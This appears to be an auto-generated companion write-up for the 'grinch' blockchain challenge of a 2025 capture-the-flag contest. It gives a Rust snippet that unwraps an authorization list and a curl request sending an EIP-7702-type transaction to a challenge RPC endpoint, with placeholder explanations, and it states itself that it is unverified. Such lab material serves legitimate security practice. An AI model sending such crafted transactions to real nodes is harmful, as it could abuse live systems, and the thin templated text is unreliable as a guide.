# grinch

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3A55EA0B312B04FA`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: challenges/blockchain/grinch/writeup/grinch.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/blockchain/grinch/writeup/grinch.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

Public nns ctf 2025 write-up for grinch.

## Concept

Public nns ctf 2025 write-up for grinch.

## Objective

Reproduce the documented solution for grinch and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```rust
to: to?.into_to()?,
chain_id: 0,
access_list: access_list.unwrap_or_default(),
authorization_list: authorization_list.unwrap(),
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl -X POST \
  -H "Content-Type: application/json" \
  -d '{
    "jsonrpc": "2.0",
    "id": 1,
    "method": "eth_sendTransaction",
    "params": [{
      "type": "0x4",
      "from": "0x826764b5D61ccB87eDA220A19d342429da82B9Cf",
      "to": "0x826764b5D61ccB87eDA220A19d342429da82B9Cf",
      "value": "0x16345785d8a0000",
      "gas": "0x5208",
      "maxFeePerGas": "0x4a817c800",
      "maxPriorityFeePerGas": "0x3b9aca00"
    }]
  }' \
  https://0ba46516-0eca-40d9-9f32-8819830f3adf.chall.dev.nnsc.tf/rpc
```

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `challenges/blockchain/grinch/writeup/grinch.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/blockchain/grinch/writeup/grinch.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
